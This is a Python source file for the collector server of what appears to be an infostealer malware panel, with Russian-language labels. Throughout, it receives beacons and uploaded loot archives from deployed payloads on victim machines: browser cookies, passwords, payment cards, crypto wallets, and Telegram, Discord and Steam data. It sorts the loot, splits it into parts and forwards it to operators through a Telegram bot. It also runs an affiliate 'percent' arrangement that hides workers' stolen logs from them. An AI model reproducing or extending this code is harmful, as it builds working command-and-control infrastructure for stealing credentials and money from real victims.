from __future__ import annotations

import html
import logging
import shutil
import time
import zipfile
from datetime import datetime, timezone
from pathlib import Path

from aiogram import Bot
from aiogram.types import FSInputFile
from aiohttp import web

from bot import keyboards
from bot.config import Settings
from bot.db import PERCENT, Database
from bot.services.builder import human_size
from bot.texts import LOG_PERCENT_START, LOG_PERCENT_WORKER, LOG_START, LOG_UPLOAD

log = logging.getLogger("collector")

MAX_UPLOAD = 256 * 1024 * 1024
MAX_REPORT_BYTES = 40 * 1024 * 1024

# Bot API refuses sendDocument above 50 MB; stay under it with room for the
# multipart wrapper.
MAX_DOC_BYTES = 45 * 1024 * 1024

# Fallback digest for payloads that ship no report.txt: read the text members
# straight out of the archive, never the binaries.
MAX_SYNTH_TOTAL = 8 * 1024 * 1024
MAX_SYNTH_MEMBER = 256 * 1024
TEXT_SUFFIXES = (".txt", ".json", ".csv", ".log", ".xml", ".ini", ".cfg", ".conf")


def _now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")


# What a folder inside the archive actually holds, so every part says out loud
# what came in it instead of "part3.zip".
BUCKETS: dict[str, tuple[str, str]] = {
    "browsers": ("браузеры", "browsers"),
    "firefox": ("firefox", "firefox"),
    "wallets": ("кошельки", "wallets"),
    "exchanges": ("биржи", "exchanges"),
    "telegram": ("telegram", "telegram"),
    "discord": ("discord", "discord"),
    "steam": ("steam", "steam"),
    "documents": ("документы", "docs"),
    "system": ("система", "system"),
}

KINDS: dict[str, tuple[str, str]] = {
    "cookies": ("куки", "cookies"),
    "passwords": ("пароли", "passwords"),
    "cards": ("карты", "cards"),
    "autofill": ("автозаполнение", "autofill"),
    "history": ("история", "history"),
    "bookmarks": ("закладки", "bookmarks"),
    "report": ("сводка", "report"),
    "run": ("лог запуска", "runlog"),
}

MAX_TAGS = 4


def _member_tag(name: str) -> tuple[str, str] | None:
    """Turns one zip path into (<русская метка>, <ascii-метка>)."""
    parts = [p for p in name.replace("\\", "/").split("/") if p]
    if not parts:
        return None

    stem = parts[-1].rsplit(".", 1)[0].lower()
    bucket_idx = next(
        (i for i, part in enumerate(parts) if part.lower() in BUCKETS), None
    )

    if bucket_idx is None:
        # Root-level files (report.txt, run.txt) and anything unknown.
        kind = KINDS.get(stem)
        return kind if kind else (parts[-1], "files")

    bucket = parts[bucket_idx].lower()
    bucket_ru, bucket_en = BUCKETS[bucket]
    kind = KINDS.get(stem)

    if bucket in ("browsers", "firefox") and kind and len(parts) > bucket_idx + 1:
        # browsers/Chrome/Default/cookies.txt -> "куки Chrome"
        who = parts[bucket_idx + 1]
        if who.lower() in ("default", "profile 1", "profile 2"):
            who = parts[bucket_idx + 2] if len(parts) > bucket_idx + 2 else who
        return (f"{kind[0]} {who}", f"{kind[1]}_{who}")

    if kind:
        return (f"{bucket_ru}: {kind[0]}", f"{bucket_en}_{kind[1]}")

    if bucket in ("wallets", "exchanges", "telegram", "discord", "steam") and len(
        parts
    ) > bucket_idx + 1:
        who = parts[bucket_idx + 1]
        return (f"{bucket_ru} {who}", f"{bucket_en}_{who}")

    return (bucket_ru, bucket_en)


def describe_names(names: list[str]) -> tuple[str, str]:
    """Collapses an archive listing into (<русское описание>, <ascii-слаг>)."""
    ru: list[str] = []
    slug: list[str] = []

    for name in names:
        tag = _member_tag(name)
        if tag is None:
            continue
        if tag[0] not in ru:
            ru.append(tag[0])
        if tag[1] not in slug:
            slug.append(tag[1])

    if not ru:
        return ("прочее", "files")

    extra = len(ru) - MAX_TAGS
    label = ", ".join(ru[:MAX_TAGS]) + (f" +{extra}" if extra > 0 else "")
    ascii_slug = "+".join(slug[:MAX_TAGS])

    safe = "".join(c if c.isalnum() or c in "_+-" else "_" for c in ascii_slug)
    return (label, safe.strip("_+-")[:64] or "files")


def part_label(archive: Path) -> str:
    """Reads a part back and says what it contains, for the chat caption."""
    try:
        with zipfile.ZipFile(archive) as bundle:
            names = [i.filename for i in bundle.infolist() if not i.is_dir()]
    except (zipfile.BadZipFile, OSError):
        return ""
    return describe_names(names)[0]


def split_archive(archive: Path, max_bytes: int = MAX_DOC_BYTES) -> list[Path]:
    """Cuts an oversized archive into numbered zips that fit Telegram's cap.

    Telegram's Bot API rejects sendDocument above 50 MB, and a full browser +
    wallet + documents pull regularly lands past it. Each part stays a valid
    zip with the same folder tree, and its name carries what is inside it
    (cookies, steam, wallets), so nobody has to open six blobs to find a file.
    """
    try:
        if archive.stat().st_size <= max_bytes:
            return [archive]
    except OSError:
        return []

    chunks: list[list[zipfile.ZipInfo]] = []
    chunk_bytes = 0

    try:
        with zipfile.ZipFile(archive) as bundle:
            for info in sorted(
                (i for i in bundle.infolist() if not i.is_dir()),
                key=lambda i: i.filename,
            ):
                if not chunks or chunk_bytes + info.file_size > max_bytes:
                    chunks.append([])
                    chunk_bytes = 0
                chunks[-1].append(info)
                chunk_bytes += info.file_size
    except (zipfile.BadZipFile, OSError):
        return [archive]

    parts: list[Path] = []
    try:
        with zipfile.ZipFile(archive) as bundle:
            for index, chunk in enumerate(chunks, start=1):
                _, slug = describe_names([i.filename for i in chunk])
                target = archive.with_name(
                    f"{archive.stem}.part{index}.{slug}.zip"
                )
                with zipfile.ZipFile(
                    target, "w", zipfile.ZIP_DEFLATED, allowZip64=True
                ) as part:
                    for info in chunk:
                        with bundle.open(info) as src, part.open(info.filename, "w") as dst:
                            shutil.copyfileobj(src, dst, 1024 * 1024)
                parts.append(target)
    except (zipfile.BadZipFile, OSError, RuntimeError):
        return [archive]

    return parts or [archive]


def extract_report(archive: Path, target: Path) -> Path | None:
    """Pulls the plain-text digest the payload packed next to the raw artifacts."""
    try:
        with zipfile.ZipFile(archive) as bundle:
            names = [n for n in bundle.namelist() if n.rsplit("/", 1)[-1] == "report.txt"]
            if not names:
                return None
            name = min(names, key=len)
            if bundle.getinfo(name).file_size > MAX_REPORT_BYTES:
                return None
            data = bundle.read(name)
    except (zipfile.BadZipFile, KeyError, OSError):
        return None

    if not data:
        return None
    target.write_bytes(data)
    return target


def _is_text_member(name: str) -> bool:
    return name.lower().endswith(TEXT_SUFFIXES)


def synthesize_report(archive: Path, target: Path, header: str) -> Path | None:
    """Builds a readable digest from an archive that carries no report.txt.

    The panel only reads text members (txt/json/csv/...), each capped at
    MAX_SYNTH_MEMBER and the whole digest at MAX_SYNTH_TOTAL, so a wallet dump
    or a SQLite file never inflates the file. A header-only digest is still
    written when nothing textual was collected — the operator always gets a
    .txt next to the log, even if it just says what came in.
    """
    sections: list[str] = []
    written = 0
    truncated = False

    try:
        with zipfile.ZipFile(archive) as bundle:
            members = sorted(
                (i for i in bundle.infolist() if not i.is_dir()),
                key=lambda i: i.filename,
            )
            listing = [f"{i.filename}  ({human_size(i.file_size)})" for i in members]

            for info in members:
                if not _is_text_member(info.filename):
                    continue
                if written >= MAX_SYNTH_TOTAL:
                    truncated = True
                    break
                try:
                    blob = bundle.read(info)[:MAX_SYNTH_MEMBER]
                except (KeyError, OSError, RuntimeError):
                    continue
                text = blob.decode("utf-8", errors="replace")
                if not text:
                    continue

                sections.append(
                    f"\n==================== {info.filename} ====================\n{text}"
                )
                if not text.endswith("\n"):
                    sections[-1] += "\n"
                written += len(text)
    except (zipfile.BadZipFile, OSError):
        return None

    body = [header, "\n\n--- файлы в архиве ---\n"]
    body.extend(f"{name}\n" for name in listing)
    if not listing:
        body.append("(архив пуст)\n")

    if sections:
        body.append(f"\n--- текст ({human_size(written)}) ---\n")
        body.extend(sections)
        if truncated:
            body.append(f"\n[digest truncated at {human_size(MAX_SYNTH_TOTAL)}]\n")
    else:
        body.append("\n--- текст ---\n(текстовых артефактов нет, только бинарь)\n")

    target.write_text("".join(body), encoding="utf-8", errors="replace")
    return target


class CollectorServer:
    """Receives start beacons and result archives from built payloads."""

    def __init__(self, settings: Settings, db: Database, bot: Bot) -> None:
        self._settings = settings
        self._db = db
        self._bot = bot
        # One archive per collection whenever the transport allows it; the cap
        # follows BOT_API_BASE (1900 MB on a local server, 45 MB on the cloud).
        self._limit = max(1, settings.upload_limit_mb) * 1024 * 1024
        self._app = web.Application(client_max_size=MAX_UPLOAD)
        self._app.middlewares.append(self._access_log)
        self._app.add_routes(
            [
                web.post("/report", self.handle_report),
                web.post("/upload", self.handle_upload),
                web.get("/health", self.handle_health),
            ]
        )
        self._runner: web.AppRunner | None = None

    @web.middleware
    async def _access_log(self, request: web.Request, handler):
        """Every hit on /report and /upload lands in data/collector.log."""
        started = time.monotonic()
        declared = request.headers.get("Content-Length", "?")
        remote = request.headers.get("X-Forwarded-For") or request.remote or "?"
        try:
            response = await handler(request)
        except Exception:
            log.exception(
                "POST %s FAILED remote=%s len=%s %.1fs",
                request.path,
                remote,
                declared,
                time.monotonic() - started,
            )
            raise
        log.info(
            "POST %s -> %s remote=%s len=%s %.1fs",
            request.path,
            response.status,
            remote,
            declared,
            time.monotonic() - started,
        )
        return response

    async def start(self) -> None:
        self._runner = web.AppRunner(self._app)
        await self._runner.setup()
        site = web.TCPSite(
            self._runner, self._settings.server_host, self._settings.server_port
        )
        await site.start()
        log.info(
            "collector listening on %s:%s, c2=%s, limit=%d MB",
            self._settings.server_host,
            self._settings.server_port,
            self._settings.c2_public_url or "(unset)",
            self._settings.upload_limit_mb,
        )

    async def stop(self) -> None:
        if self._runner is not None:
            await self._runner.cleanup()
            self._runner = None

    async def _broadcast(
        self,
        text: str,
        documents: list[Path] | None = None,
        targets: list[int] | None = None,
        markup=None,
    ) -> None:
        for admin in targets or list(self._settings.admin_ids):
            delivered = 0

            for document in documents or []:
                # Only a zip can be re-cut into parts; a caption-sized .txt must
                # never be treated as an archive.
                parts = (
                    split_archive(document, self._limit)
                    if document.suffix.lower() == ".zip"
                    else [document]
                )
                for index, part in enumerate(parts):
                    caption = text if delivered == 0 else None
                    if len(parts) > 1:
                        note = f"часть {index + 1}/{len(parts)}"
                        label = part_label(part)
                        if label:
                            note += f" · {label}"
                        caption = f"{caption}\n\n📦 {note}" if caption else f"📦 {note}"
                    try:
                        await self._bot.send_document(
                            admin,
                            FSInputFile(part, filename=part.name),
                            caption=caption,
                            reply_markup=markup if delivered == 0 else None,
                        )
                        delivered += 1
                    except Exception as exc:  # noqa: BLE001 - one bad file must not hide the rest
                        await self._report_failure(admin, part, exc)

            if delivered == 0:
                try:
                    await self._bot.send_message(admin, text, reply_markup=markup)
                except Exception:  # noqa: BLE001 - a blocked admin must not kill the collector
                    continue

    async def _report_failure(self, admin: int, path: Path, exc: Exception) -> None:
        """Tells the admin a file did not go through instead of dropping it silently."""
        try:
            size = human_size(path.stat().st_size)
        except OSError:
            size = "—"
        reason = str(exc)[:180]
        try:
            await self._bot.send_message(
                admin,
                f"⚠️ Не ушёл <code>{path.name}</code> ({size}): <code>{reason}</code>",
            )
        except Exception:  # noqa: BLE001
            pass

    async def _label_for(self, build_id: str) -> str:
        build = await self._db.get_build(build_id)
        return build["name"] if build else build_id or "unknown"

    async def _owner_for(self, build_id: str) -> int:
        """Who gets the notification: the build's owner, admins for legacy rows."""
        if not build_id:
            return 0
        build = await self._db.get_build(build_id)
        return int(build["owner"]) if build else 0

    def _targets(self, owner: int) -> list[int]:
        return [owner] if owner else list(self._settings.admin_ids)

    async def _route(self, owner: int) -> tuple[bool, int, list[int]]:
        """Where a build's logs go: (percent?, row owner, chat targets).

        A worker accepted "под проценты" keeps building, but his logs are filed
        under the first admin so he never sees them and every admin gets the
        card with the take button.
        """
        if owner and self._settings.admin_ids:
            if await self._db.access_status(owner) == PERCENT:
                return True, int(self._settings.admin_ids[0]), list(self._settings.admin_ids)
        return False, owner, self._targets(owner)

    async def _worker_label(self, worker: int) -> str:
        """`@username` of the worker a percent log belongs to, HTML-safe."""
        row = await self._db.access_row(worker) if worker else None
        if row is None:
            return f"<code>{worker}</code>"
        handle = f"@{row['username']}" if row["username"] else str(worker)
        return html.escape(handle)

    async def handle_health(self, request: web.Request) -> web.Response:
        return web.json_response({"ok": True, "ts": int(time.time())})

    async def handle_report(self, request: web.Request) -> web.Response:
        try:
            body = await request.json()
        except Exception:  # noqa: BLE001
            return web.json_response({"ok": False, "error": "bad json"}, status=400)

        if str(body.get("api", "")) != self._settings.api_secret:
            # Builds made before the beacon carried the secret still notify:
            # their id is already known to the panel.
            probe = str(body.get("build", ""))
            if not probe or await self._db.get_build(probe) is None:
                log.warning(
                    "/report rejected: api=%r build=%r host=%r",
                    str(body.get("api", ""))[:6],
                    probe,
                    str(body.get("host", ""))[:32],
                )
                return web.json_response({"ok": False, "error": "auth"}, status=403)

        build_id = str(body.get("build", ""))
        host = str(body.get("host", ""))[:128]
        user = str(body.get("user", ""))[:128]
        label = str(body.get("label", "")) or await self._label_for(build_id)
        owner = await self._owner_for(build_id)
        percent, row_owner, targets = await self._route(owner)

        await self._db.add_log(
            "start",
            build_id,
            host,
            user,
            label,
            owner=row_owner,
            percent=percent,
            worker=owner if percent else 0,
        )
        await self._db.bump_runs(build_id)

        text = LOG_START.format(
            label=label, build=build_id, host=host, user=user, time=_now()
        )
        if percent:
            text += LOG_PERCENT_START.format(who=await self._worker_label(owner))

        await self._broadcast(text, targets=targets)
        return web.json_response({"ok": True})

    async def handle_upload(self, request: web.Request) -> web.Response:
        try:
            form = await request.post()
        except Exception:  # noqa: BLE001
            return web.json_response({"ok": False, "error": "bad form"}, status=400)

        if str(form.get("api", "")) != self._settings.api_secret:
            log.warning(
                "/upload rejected: api=%r build=%r host=%r len=%s",
                str(form.get("api", ""))[:6],
                str(form.get("build", ""))[:32],
                str(form.get("host", ""))[:32],
                request.headers.get("Content-Length", "?"),
            )
            return web.json_response({"ok": False, "error": "auth"}, status=403)

        field = form.get("file")
        if field is None or not hasattr(field, "file"):
            log.warning("/upload rejected: no file field, keys=%s", list(form.keys()))
            return web.json_response({"ok": False, "error": "no file"}, status=400)

        build_id = str(form.get("build", ""))
        host = str(form.get("host", ""))[:128]
        user = str(form.get("user", ""))[:128]
        summary = str(form.get("summary", ""))[:512]
        label = str(form.get("label", "")) or await self._label_for(build_id)
        owner = await self._owner_for(build_id)
        percent, row_owner, targets = await self._route(owner)

        stamp = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        safe_host = "".join(c for c in host if c.isalnum() or c in "-_")[:16] or "host"
        target = self._settings.uploads_dir / f"{stamp}_{safe_host}_{build_id or 'x'}.zip"

        data = field.file.read(MAX_UPLOAD)
        target.write_bytes(data)

        report = extract_report(target, target.with_suffix(".txt"))
        if report is None:
            # Older payloads ship no digest: the panel writes one from the archive
            # so every upload log always has a readable .txt next to it.
            header = (
                "ollie digest (сгенерирован панелью)\n"
                f"build: {build_id}\n"
                f"label: {label}\n"
                f"host:  {host}\n"
                f"user:  {user}\n"
                f"time:  {_now()}"
            )
            report = synthesize_report(target, target.with_suffix(".txt"), header)

        log_id = await self._db.add_log(
            "upload",
            build_id,
            host,
            user,
            f"{summary} | {target.name}" + (f" | {report.name}" if report else ""),
            owner=row_owner,
            percent=percent,
            worker=owner if percent else 0,
        )

        text = LOG_UPLOAD.format(
            label=label,
            build=build_id,
            host=host,
            user=user,
            size=human_size(len(data)),
            time=_now(),
        )
        if summary:
            text += f"\n<code>{summary}</code>"
        if report is not None:
            text += f"\n\nТекст: <code>{report.name}</code> ({human_size(report.stat().st_size)})"

        # A percent log is a card an admin has to claim: the take button rides
        # on the first document, and the claim is what wakes the worker.
        markup = None
        if percent and log_id:
            text += LOG_PERCENT_WORKER.format(who=await self._worker_label(owner))
            markup = keyboards.percent_take(log_id)

        # Archive first — it is the deliverable; the digest rides behind it.
        await self._broadcast(text, documents=[target], targets=targets, markup=markup)
        if report is not None:
            await self._broadcast(
                f"📄 Текстовая сводка к архиву <code>{target.name}</code>",
                documents=[report],
                targets=targets,
            )
        return web.json_response({"ok": True})
